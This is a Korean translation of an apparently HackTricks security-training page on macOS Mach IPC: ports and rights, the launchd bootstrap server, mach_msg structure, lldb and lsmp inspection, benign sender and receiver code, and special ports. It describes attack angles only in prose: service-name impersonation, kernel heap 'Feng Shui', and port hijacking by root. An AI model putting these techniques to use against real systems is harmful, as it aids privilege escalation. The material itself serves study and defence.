# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - 프로세스 간 통신

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>포트를 통한 Mach 메시징

### <span class="translation-source-anchor" id="basic-information"></span>기본 정보

Mach는 리소스를 공유하는 **최소 단위**로 **태스크**를 사용하며, 각 태스크에는 **여러 스레드**가 포함될 수 있습니다. 이러한 **태스크와 스레드는 POSIX 프로세스 및 스레드에 각각 1:1로 대응합니다**.

태스크 간 통신은 단방향 통신 채널을 사용하는 Mach 프로세스 간 통신(IPC)을 통해 이루어집니다. **메시지는 포트 간에 전송되며**, 포트는 커널이 관리하는 일종의 **메시지 큐** 역할을 합니다.

**포트**는 Mach IPC의 **기본** 요소입니다. 포트를 사용해 메시지를 **보내고 받을** 수 있습니다.

각 프로세스에는 **IPC 테이블**이 있으며, 여기서 **프로세스의 Mach 포트**를 찾을 수 있습니다. Mach 포트의 이름은 실제로 숫자(커널 객체를 가리키는 포인터)입니다.

프로세스는 일부 권한과 함께 포트 이름을 **다른 태스크로** 보낼 수도 있으며, 커널은 해당 항목이 **다른 태스크의 IPC 테이블**에 나타나게 합니다.

### <span class="translation-source-anchor" id="port-rights"></span>포트 권한

태스크가 수행할 수 있는 작업을 정의하는 포트 권한은 통신에서 핵심적인 역할을 합니다. 가능한 **포트 권한**은 다음과 같습니다([여기서 가져온 정의](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **수신 권한**은 포트로 전송된 메시지를 받을 수 있게 합니다. Mach 포트는 MPSC(다중 생산자, 단일 소비자) 큐이므로, 시스템 전체에서 각 포트에는 **수신 권한이 하나만 존재할 수 있습니다** (여러 프로세스가 파이프 하나의 읽기 끝에 대한 파일 디스크립터를 보유할 수 있는 파이프와는 다릅니다).
  - **수신 권한이 있는 태스크**는 메시지를 받고 **전송 권한을 생성**하여 메시지를 보낼 수 있습니다. 처음에는 **소유 태스크만 해당 포트에 대한 수신 권한을 가집니다**.
  - 수신 권한의 소유자가 **종료되거나** 해당 포트를 파괴하면, **전송 권한은 쓸모없어집니다(데드 네임).**
- **전송 권한**은 포트로 메시지를 보낼 수 있게 합니다.
  - 전송 권한은 **복제**할 수 있으므로, 전송 권한을 가진 태스크는 권한을 복제해 **세 번째 태스크에 부여할** 수 있습니다.
  - **포트 권한**은 Mac 메시지를 통해 **전달**할 수도 있다는 점에 유의하세요.
- **1회 전송 권한**은 포트로 메시지 하나를 보낼 수 있게 한 다음 사라집니다.
  - 이 권한은 **복제할** 수 **없지만**, **이동**할 수 있습니다.
- **포트 세트 권한**은 단일 포트가 아닌 _포트 세트_ 를 나타냅니다. 포트 세트에서 메시지를 꺼내면 세트에 포함된 포트 중 하나에서 메시지를 꺼냅니다. 포트 세트는 Unix의 `select`/`poll`/`epoll`/`kqueue`와 매우 비슷한 방식으로 여러 포트를 동시에 감시하는 데 사용할 수 있습니다.
- **데드 네임**은 실제 포트 권한이 아니라 단순한 자리표시자입니다. 포트가 파괴되면 해당 포트에 대한 기존의 모든 포트 권한은 데드 네임으로 바뀝니다.

**태스크는 SEND 권한을 다른 태스크에 전달할 수 있어**, 다른 태스크가 응답 메시지를 보낼 수 있습니다. **SEND 권한은 복제할 수도 있으므로, 태스크가 권한을 복제해 세 번째 태스크에 부여할 수 있습니다**. 이러한 기능과 **부트스트랩 서버**라는 중개 프로세스를 결합하면 태스크 간에 효과적으로 통신할 수 있습니다.

### <span class="translation-source-anchor" id="file-ports"></span>파일 포트

파일 포트를 사용하면 파일 디스크립터를 Mach 포트(Mach 포트 권한 사용)에 캡슐화할 수 있습니다. 주어진 파일 디스크립터에서 `fileport`를 `fileport_makeport`로 생성하고, `fileport`에서 파일 디스크립터를 `fileport_makefd`로 생성할 수 있습니다.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>통신 설정

앞서 언급했듯이 Mach 메시지를 사용해 권한을 보낼 수 있지만, Mach 메시지를 보낼 권한이 이미 없으면 **권한을 보낼 수 없습니다** . 그렇다면 최초 통신은 어떻게 설정할까요?

이를 위해 **부트스트랩 서버** (macOS의 **launchd** )가 관여합니다. **누구나 부트스트랩 서버에 대한 SEND 권한을 얻을 수 있으므로**, 서버에 다른 프로세스로 메시지를 보낼 권한을 요청할 수 있습니다.

1. 작업 **A**는 **새 포트**를 만들고, 해당 포트에 대한 **RECEIVE 권한**을 얻습니다.
2. RECEIVE 권한을 보유한 작업 **A**는 **해당 포트의 SEND 권한을 생성합니다**.
3. 작업 **A**는 **부트스트랩 서버**와 **연결**을 설정한 다음, 처음에 만든 포트의 **SEND 권한을 서버에 보냅니다** .
   - 누구나 부트스트랩 서버에 대한 SEND 권한을 얻을 수 있다는 점을 기억하세요.
4. 작업 A는 `bootstrap_register` 메시지를 부트스트랩 서버에 보내 지정된 포트를 `com.apple.taska`와 같은 이름에 **연결합니다** .
5. 작업 **B**는 부트스트랩 서버와 상호작용하여 서비스 이름을 **조회**하는 부트스트랩 **lookup**을 수행합니다(`bootstrap_lookup`). 서버가 응답할 수 있도록 작업 B는 조회 메시지에 이전에 생성한 포트에 대한 **SEND 권한을 담아 보냅니다** . 조회가 성공하면 **서버는 작업 A로부터 받은 SEND 권한을 복제해** **작업 B에 전송합니다**.
   - 누구나 부트스트랩 서버에 대한 SEND 권한을 얻을 수 있다는 점을 기억하세요.
6. 이 SEND 권한으로 **작업 B**는 **작업 A에** **메시지를** **보낼** 수 있습니다.
7. 양방향 통신을 하려면 보통 작업 **B**가 **RECEIVE** 권한과 **SEND** 권한이 있는 새 포트를 만든 뒤, 작업 **A에 SEND 권한을 전달하여** 작업 A가 작업 B에 메시지를 보낼 수 있게 합니다(양방향 통신).

부트스트랩 서버는 작업이 주장하는 서비스 이름을 **인증할 수 없습니다** . 즉, **작업**이 **어떤 시스템 작업이든 사칭**할 수 있습니다. 예를 들어 **인증 서비스 이름이라고 거짓으로 주장한** 뒤 모든 요청을 승인할 수 있습니다.

이후 Apple은 **시스템에서 제공하는 서비스의 이름**을 **SIP로 보호되는** 디렉터리인 `/System/Library/LaunchDaemons`와 `/System/Library/LaunchAgents`의 보안 구성 파일에 저장합니다. 각 서비스 이름과 함께 **연결된 바이너리도 저장됩니다**. 부트스트랩 서버는 각 서비스 이름에 대해 **RECEIVE 권한을 만들고 보유합니다**.

이렇게 미리 정의된 서비스의 경우 **조회 절차가 약간 다릅니다**. 서비스 이름을 조회하면 launchd가 해당 서비스를 동적으로 시작합니다. 새로운 절차는 다음과 같습니다.

- 작업 **B**가 서비스 이름에 대한 부트스트랩 **조회**를 시작합니다.
- **launchd**는 작업이 실행 중인지 확인하고, 실행 중이 아니면 작업을 **시작합니다** .
- 작업 **A** (서비스)가 부트스트랩 **체크인**을 수행합니다(`bootstrap_check_in()`). 여기서 **부트스트랩** 서버는 SEND 권한을 만들어 보유하고, **RECEIVE 권한을 작업 A로 이전합니다**.
- launchd는 **SEND 권한을 복제해 작업 B에 보냅니다**.
- 작업 **B**는 **RECEIVE** 권한과 **SEND** 권한을 가진 새 포트를 생성하고, **SEND 권한을 작업 A에 부여**합니다(svc). 그러면 작업 A가 TASK B에 메시지를 보낼 수 있어 양방향 통신이 가능합니다.

하지만 이 과정은 미리 정의된 시스템 작업에만 적용됩니다. 시스템 작업이 아닌 작업은 원래 설명된 방식대로 계속 작동하므로, 잠재적으로 사칭이 가능할 수 있습니다.

> [!CAUTION]
> 따라서 launchd가 충돌해서는 안 됩니다. 충돌하면 시스템 전체가 다운됩니다.

### <span class="translation-source-anchor" id="a-mach-message"></span>Mach 메시지

[자세한 내용은 여기에서 확인하세요](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

시스템 호출인 `mach_msg` 함수는 Mach 메시지를 보내고 받는 데 사용됩니다. 이 함수의 첫 번째 인수로 보낼 메시지를 전달해야 합니다. 이 메시지는 `mach_msg_header_t` 구조체로 시작하고, 그 뒤에 실제 메시지 내용이 이어져야 합니다. 구조체는 다음과 같이 정의됩니다:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

_**수신 권한**_ 이 있는 프로세스는 Mach 포트에서 메시지를 받을 수 있습니다. 반대로 **송신자**에게는 _**송신**_ 권한 또는 _**1회 송신 권한**_ 이 부여됩니다. 1회 송신 권한은 메시지 하나만 보낼 수 있으며, 메시지를 보내고 나면 무효화됩니다.<sup>[[11]](#references)</sup>

첫 번째 필드인 **`msgh_bits`** 는 비트맵입니다:

- 첫 번째 비트(최상위 비트)는 메시지가 복합 메시지임을 나타내는 데 사용됩니다(자세한 내용은 아래 참조).
- 세 번째와 네 번째 비트는 커널에서 사용합니다.
- 두 번째 바이트의 **하위 5비트**는 **바우처**에 사용할 수 있습니다. 바우처는 키/값 쌍을 전송하는 또 다른 유형의 포트입니다.
- 세 번째 바이트의 **하위 5비트**는 **로컬 포트**에 사용할 수 있습니다.
- 네 번째 바이트의 **하위 5비트**는 **원격 포트**에 사용할 수 있습니다.

바우처, 로컬 포트, 원격 포트에 지정할 수 있는 유형은 다음과 같습니다([**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) 참조):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

예를 들어 `MACH_MSG_TYPE_MAKE_SEND_ONCE`를 사용하면 이 포트에 대해 **1회 송신** **권한**을 파생하여 전달해야 한다고 **지정**할 수 있습니다. 수신자가 응답하지 못하도록 `MACH_PORT_NULL`을 지정할 수도 있습니다.

손쉬운 **양방향 통신**을 위해 프로세스는 Mach **메시지 헤더**에서 _응답 포트_ (**`msgh_local_port`**)라고 하는 **Mach 포트**를 지정할 수 있으며, 이 포트를 통해 메시지의 **수신자** 는 이 메시지에 **응답을 보낼** 수 있습니다.

> [!TIP]
> 응답을 기대하는 XPC 메시지(`xpc_connection_send_message_with_reply` 및 `xpc_connection_send_message_with_reply_sync`)에서는 이러한 양방향 통신 방식을 사용합니다. 하지만 앞서 설명했듯이 양방향 통신을 구현할 때는 **일반적으로 서로 다른 포트를 생성**합니다.

메시지 헤더의 나머지 필드는 다음과 같습니다:

- `msgh_size`: 전체 패킷의 크기입니다.
- `msgh_remote_port`: 이 메시지를 보내는 포트입니다.
- `msgh_voucher_port`: [Mach 바우처](https://robert.sesek.com/2023/6/mach_vouchers.html)입니다.
- `msgh_id`: 수신자가 해석하는 이 메시지의 ID입니다.

> [!CAUTION]
>  **mach 메시지는 `mach port`를 통해 전송되며**, mach 커널에 내장된 **단일 수신자**, **다중 송신자** 통신 채널입니다. **여러 프로세스**가 mach 포트로 **메시지를 보낼** 수 있지만, 언제든지 **단 하나의 프로세스만 읽을** 수 있습니다.

메시지는 **`mach_msg_header_t`** 헤더 뒤에 **본문**과 **트레일러** (있는 경우)로 구성되며, 메시지에 대한 응답 권한을 부여할 수 있습니다. 이런 경우 커널은 메시지를 한 태스크에서 다른 태스크로 전달하기만 하면 됩니다.

**트레일러**는 **커널이 메시지에 추가하는 정보**이며(사용자가 설정할 수 없음), 메시지 수신 시 `MACH_RCV_TRAILER_<trailer_opt>` 플래그를 사용해 요청할 수 있습니다(요청할 수 있는 정보는 여러 종류입니다).

#### <span class="translation-source-anchor" id="complex-messages"></span>복합 메시지

하지만 추가 포트 권한을 전달하거나 메모리를 공유하는 경우처럼 더 **복잡한** 메시지도 있습니다. 이런 경우 커널은 해당 객체도 수신자에게 보내야 합니다. 이 경우 헤더의 최상위 비트인 `msgh_bits`가 설정됩니다.

전달 가능한 디스크립터는 [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)에 정의되어 있습니다:<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

32비트에서는 모든 디스크립터의 크기가 12B이고 디스크립터 유형은 11번째 바이트에 있습니다. 64비트에서는 크기가 달라집니다.

> [!CAUTION]
> 커널은 디스크립터를 한 태스크에서 다른 태스크로 복사하지만, 먼저 **커널 메모리에 사본을 생성**합니다. "풍수(Feng Shui)"라고 알려진 이 기법은 여러 익스플로잇에서 악용되어, 프로세스가 디스크립터를 자기 자신에게 보내게 함으로써 **커널이 자체 메모리에 데이터를 복사**하도록 합니다. 그런 다음 프로세스는 메시지를 수신할 수 있습니다(커널이 해당 메시지를 해제합니다).
>
> 또한 **취약한 프로세스에 포트 권한을 보낼** 수도 있으며, 해당 포트 권한은 프로세스에서 처리하지 않더라도 프로세스에 나타납니다.

### <span class="translation-source-anchor" id="mac-ports-apis"></span>Mac 포트 API

포트는 태스크 네임스페이스와 연결되어 있으므로 포트를 생성하거나 검색할 때 태스크 네임스페이스도 조회됩니다(자세한 내용은 `mach/mach_port.h` 참조):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: 포트를 **생성**합니다.
  - `mach_port_allocate`는 **포트 집합**도 생성할 수 있습니다. 이는 여러 포트에 대한 수신 권한입니다. 메시지를 수신할 때마다 메시지가 온 포트가 표시됩니다.
- `mach_port_allocate_name`: 포트 이름을 변경합니다(기본값은 32비트 정수).
- `mach_port_names`: 대상의 포트 이름을 가져옵니다.
- `mach_port_type`: 이름에 대해 태스크가 보유한 권한을 가져옵니다.
- `mach_port_rename`: 포트 이름을 바꿉니다(FD에서 dup2를 사용하는 것과 유사).
- `mach_port_allocate`: 새 RECEIVE, PORT_SET 또는 DEAD_NAME을 할당합니다.
- `mach_port_insert_right`: RECEIVE 권한이 있는 포트에 새 권한을 생성합니다.
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: **mach 메시지를 보내고 받는** 데 사용되는 함수입니다. overwrite 버전은 메시지 수신에 사용할 별도의 버퍼를 지정할 수 있습니다(다른 버전은 기존 버퍼를 재사용합니다).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>mach_msg 디버깅

메시지를 보내고 받는 데 **`mach_msg`** 와 **`mach_msg_overwrite`** 함수가 사용되므로, 이 함수들에 중단점을 설정하면 송수신되는 메시지를 검사할 수 있습니다.

예를 들어 디버깅할 수 있는 애플리케이션의 디버깅을 시작하면, 이 함수를 사용하는 **`libSystem.B`이 로드됩니다**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

**`mach_msg`** 의 인수를 확인하려면 레지스터를 살펴보세요. 인수는 다음과 같습니다([mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

레지스터에서 값을 가져옵니다:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

첫 번째 인수를 확인하여 메시지 헤더를 검사합니다:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

이런 `mach_msg_bits_t` 유형은 응답을 허용하는 데 매우 흔히 사용됩니다.

### <span class="translation-source-anchor" id="enumerate-ports"></span>포트 열거

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**name**은 포트에 할당된 기본 이름입니다(처음 3바이트에서 **증가하는** 방식을 확인하세요). **`ipc-object`** 는 포트의 **난독화된** 고유 **식별자**입니다.\
**`send`** 권한만 있는 포트는 포트의 **소유자** (포트 이름 + pid)를 식별한다는 점도 참고하세요.\
또한 **`+`** 는 **같은 포트에 연결된 다른 작업**을 나타내는 데 사용됩니다.

또한 SIP를 비활성화하면(필요한 `com.apple.system-task-port` 때문에) [**procesxp**](https://www.newosxbook.com/tools/procexp.html)를 사용해 **등록된 서비스 이름**도 확인할 수 있습니다:

```
procesp 1 ports
```

이 도구는 [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)에서 다운로드하여 iOS에 설치할 수 있습니다.

### <span class="translation-source-anchor" id="code-example"></span>코드 예제

**보내는 쪽**이 포트를 **할당하고** , 이름이 `org.darlinghq.example`인 **send 권한**을 만들어 이를 **bootstrap server**로 보내는 반면, 보내는 쪽은 해당 이름의 **send 권한**을 요청해 이를 사용하여 메시지를 **보냅니다**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>특권 포트

일부 특수 포트에 대해 **SEND** 권한이 있으면 태스크가 **특정한 민감 작업을 수행하거나 민감한 데이터에 접근**할 수 있습니다. 이러한 포트는 기능뿐 아니라 **태스크 간에 SEND 권한을 공유**할 수 있다는 점에서도 공격자에게 흥미로운 대상입니다.

### <span class="translation-source-anchor" id="host-special-ports"></span>호스트 특수 포트

이 포트들은 숫자로 표시됩니다.

**SEND** 권한은 **`host_get_special_port`** 를 호출해 얻을 수 있으며, **RECEIVE** 권한은 **`host_set_special_port`** 를 호출해 얻을 수 있습니다. 하지만 두 호출 모두 **`host_priv`** 포트를 필요로 하며, 이 포트에는 루트만 접근할 수 있습니다. 또한 과거에는 루트가 **`host_set_special_port`** 를 호출해 임의의 포트를 탈취할 수 있었으며, 예를 들어 `HOST_KEXTD_PORT`를 탈취해 코드 서명을 우회할 수 있었습니다(SIP는 이제 이를 방지합니다).

다음은 두 그룹으로 나뉩니다. **처음 7개 포트는 커널이 소유하며** , 1번은 `HOST_PORT`, 2번은 `HOST_PRIV_PORT`, 3번은 `HOST_IO_MASTER_PORT`, 7번은 `HOST_MAX_SPECIAL_KERNEL_PORT`입니다.\
**부터** 번호 **8**로 시작하는 포트는 **시스템 데몬이 소유하며** , 다음에 선언되어 있습니다. [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **호스트 포트**: 프로세스가 이 포트에 대한 **SEND** 권한을 가지고 있으면 다음과 같은 루틴을 호출하여 이를 호출하는 **시스템**에 관한 **정보**를 얻을 수 있습니다.
  - `host_processor_info`: 프로세서 정보 가져오기
  - `host_info`: 호스트 정보 가져오기
  - `host_virtual_physical_table_info`: 가상/물리 페이지 테이블(MACH_VMDEBUG 필요)
  - `host_statistics`: 호스트 통계 가져오기
  - `mach_memory_info`: 커널 메모리 레이아웃 가져오기
- **호스트 권한 포트**: 이 포트에 대한 **SEND** 권한이 있는 프로세스는 부팅 데이터를 표시하거나 커널 확장 프로그램 로드를 시도하는 등의 **권한 있는 작업**을 수행할 수 있습니다. 이 권한을 얻으려면 **프로세스가 루트여야 합니다** .
  - 또한 **`kext_request`** API를 호출하려면 **`com.apple.private.kext*`** 와 같은 다른 권한 부여 항목이 필요하며, 이는 Apple 바이너리에만 부여됩니다.
  - 호출할 수 있는 다른 루틴은 다음과 같습니다.
    - `host_get_boot_info`: Get `machine_boot_info()`
    - `host_priv_statistics`: 권한 있는 통계 가져오기
    - `vm_allocate_cpm`: 연속된 물리 메모리 할당
    - `host_processors`: 호스트 프로세서에 대한 전송 권한
    - `mach_vm_wire`: 메모리를 상주 상태로 만들기
  - **root**는 이 권한에 접근할 수 있으므로 `host_set_[special/exception]_port[s]`를 호출해 **호스트의 특수 포트 또는 예외 포트를 가로챌** 수 있습니다.

다음 명령을 실행하면 **모든 호스트 특수 포트를 확인할** 수 있습니다.

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>태스크 특수 포트

이 포트들은 잘 알려진 서비스용으로 예약되어 있습니다. `task_[get/set]_special_port`를 호출해 가져오거나 설정할 수 있습니다. `task_special_ports.h`에서 확인할 수 있습니다.

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

[여기](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)에서:<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[태스크 자체 전송 권한]: 이 태스크를 제어하는 데 사용하는 포트입니다. 태스크에 영향을 주는 메시지를 보내는 데 사용됩니다. **mach_task_self(아래 태스크 포트 참조)** 가 반환하는 포트입니다.
- **TASK_BOOTSTRAP_PORT**\[부트스트랩 전송 권한]: 태스크의 부트스트랩 포트입니다. 다른 시스템 서비스 포트를 반환하도록 요청하는 메시지를 보내는 데 사용됩니다.
